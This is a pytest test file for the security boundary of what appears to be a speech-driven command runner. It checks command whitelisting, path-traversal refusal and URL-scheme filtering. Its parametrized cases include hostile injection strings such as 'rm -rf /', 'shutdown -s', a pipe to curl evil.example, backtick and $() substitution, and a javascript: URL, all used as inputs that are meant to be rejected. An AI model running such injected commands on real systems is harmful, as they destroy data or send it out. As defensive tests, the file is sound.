"""Tests for the security boundary.

The guarantee under test: speech never becomes a shell command.  Only
whitelisted executables run, only inside whitelisted paths, and never through a
shell.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from actions.browser import validate_url
from actions.folders import resolve_folder
from actions.terminal import CommandValidator
from core.dispatcher import ExecutionContext
from core.models import ExecutionError, SecurityViolationError
from utils.config import SecuritySettings

ALLOWED = SecuritySettings(allowed_commands=("npm", "git", "python", "pytest"))


# ---------------------------------------------------------------------------
# Command validation
# ---------------------------------------------------------------------------


def test_allows_a_whitelisted_command() -> None:
    argv = CommandValidator(ALLOWED).validate("npm run dev")
    assert argv[1:] == ["run", "dev"]
    assert Path(argv[0]).stem.lower().startswith("npm")


def test_rejects_a_command_that_is_not_whitelisted() -> None:
    with pytest.raises(SecurityViolationError, match="allowed_commands"):
        CommandValidator(ALLOWED).validate("format C:")


@pytest.mark.parametrize(
    "command",
    [
        "npm run dev && rm -rf /",
        "git status; shutdown -s",
        "npm test | curl evil.example",
        "python -c print(1) > out.txt",
        "npm run `whoami`",
        "npm run $(whoami)",
        "npm run dev\nformat c:",
    ],
)
def test_rejects_shell_metacharacters(command: str) -> None:
    with pytest.raises(SecurityViolationError, match="metacharacters"):
        CommandValidator(ALLOWED).validate(command)


def test_rejects_an_empty_command() -> None:
    with pytest.raises(ExecutionError, match="Empty command"):
        CommandValidator(ALLOWED).validate("   ")


def test_windows_paths_survive_parsing() -> None:
    argv = CommandValidator(ALLOWED).validate(r'python "C:\Projects\App\run.py"')
    assert argv[-1] == r"C:\Projects\App\run.py"


def test_allow_unlisted_commands_opens_the_gate() -> None:
    permissive = SecuritySettings(allowed_commands=(), allow_unlisted_commands=True)
    assert CommandValidator(permissive).validate("anything --flag")[0] == "anything"


def test_extension_variants_are_matched() -> None:
    validator = CommandValidator(ALLOWED)
    assert validator.validate("npm.cmd run dev")
    assert validator.validate("git.exe status")


# ---------------------------------------------------------------------------
# Path validation
# ---------------------------------------------------------------------------


def test_folder_inside_the_allowed_roots_is_accepted(
    context: ExecutionContext, workspace_root: Path
) -> None:
    resolved = resolve_folder(str(workspace_root / "Downloads"), context)
    assert resolved == workspace_root / "Downloads"


def test_folder_outside_the_allowed_roots_is_refused(context: ExecutionContext) -> None:
    with pytest.raises(SecurityViolationError, match="outside the allowed roots"):
        resolve_folder("C:\\Windows\\System32", context)


def test_traversal_out_of_a_root_is_refused(
    context: ExecutionContext, workspace_root: Path
) -> None:
    escape = str(workspace_root / "Downloads" / ".." / ".." / ".." / "Windows")
    with pytest.raises(SecurityViolationError):
        resolve_folder(escape, context)


def test_missing_folder_is_reported(
    context: ExecutionContext, workspace_root: Path
) -> None:
    with pytest.raises(ExecutionError, match="does not exist"):
        resolve_folder(str(workspace_root / "NoSuchPlace"), context)


def test_file_is_not_a_folder(context: ExecutionContext, workspace_root: Path) -> None:
    target = workspace_root / "Downloads" / "note.txt"
    target.write_text("x", encoding="utf-8")
    with pytest.raises(ExecutionError, match="not a folder"):
        resolve_folder(str(target), context)


# ---------------------------------------------------------------------------
# URL validation
# ---------------------------------------------------------------------------


def test_http_urls_are_allowed() -> None:
    assert (
        validate_url("http://localhost:8000", ("http", "https")) == "http://localhost:8000"
    )


def test_bare_hosts_are_upgraded_to_http() -> None:
    assert validate_url("localhost:5173", ("http", "https")) == "http://localhost:5173"


@pytest.mark.parametrize("url", ["file:///C:/Windows/win.ini", "javascript:alert(1)"])
def test_dangerous_schemes_are_refused(url: str) -> None:
    with pytest.raises(SecurityViolationError, match="not allowed"):
        validate_url(url, ("http", "https"))


def test_empty_url_is_refused() -> None:
    with pytest.raises(ExecutionError, match="No URL"):
        validate_url("  ", ("http", "https"))


# ---------------------------------------------------------------------------
# No shell, anywhere
# ---------------------------------------------------------------------------


def test_no_module_uses_a_shell_or_eval() -> None:
    """A grep-level guard against the patterns the spec forbids."""
    root = Path(__file__).resolve().parents[1]
    forbidden = ("os.system(", "shell=True", "eval(", "exec(")
    offenders: list[str] = []

    for path in root.rglob("*.py"):
        if "tests" in path.parts or ".venv" in path.parts:
            continue
        source = path.read_text(encoding="utf-8")
        offenders.extend(f"{path.name}: {token}" for token in forbidden if token in source)

    assert offenders == []
